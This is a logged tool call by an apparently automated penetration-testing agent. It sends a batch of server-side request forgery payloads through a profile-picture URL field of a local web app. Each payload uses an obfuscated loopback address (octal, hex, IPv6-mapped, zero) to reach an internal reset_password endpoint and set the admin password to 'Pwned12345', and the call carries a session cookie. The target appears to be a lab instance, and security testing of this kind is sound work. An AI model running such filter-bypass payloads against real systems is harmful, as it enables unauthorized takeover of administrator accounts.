# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"测试 udp/主机名其他变体：0177.0.0.1 八进制、0x7f.1、以及 IPv6 映射 [::ffff:127.0.0.1]；一次性批量发","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"email":"t1@example.com","first_name":"T","last_name":"U","profile_picture_url":"{{params(url)}}"},"fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VybmFtZSI6InRlc3RlcjEifQ.aw2OZw.fUCvABymEXpISxRt-sAvtQlHemU"},"max-body-size":150,"max-requests":5,"method":"POST","url":"http://127.0.0.1:32822/profile","variables":{"url":["http://0177.0.0.1:32822/reset_password?username=admin\u0026newpassword=Pwned12345","http://0x7f.0.0.1:32822/reset_password?username=admin\u0026newpassword=Pwned12345","http://[::ffff:127.0.0.1]:32822/reset_password?username=admin\u0026newpassword=Pwned12345","http://0:32822/reset_password?username=admin\u0026newpassword=Pwned12345","http://[0:0:0:0:0:0:0:1]:32822/reset_password?username=admin\u0026newpassword=Pwned12345"]}},"identifier":"ssrf_batch3"}
```

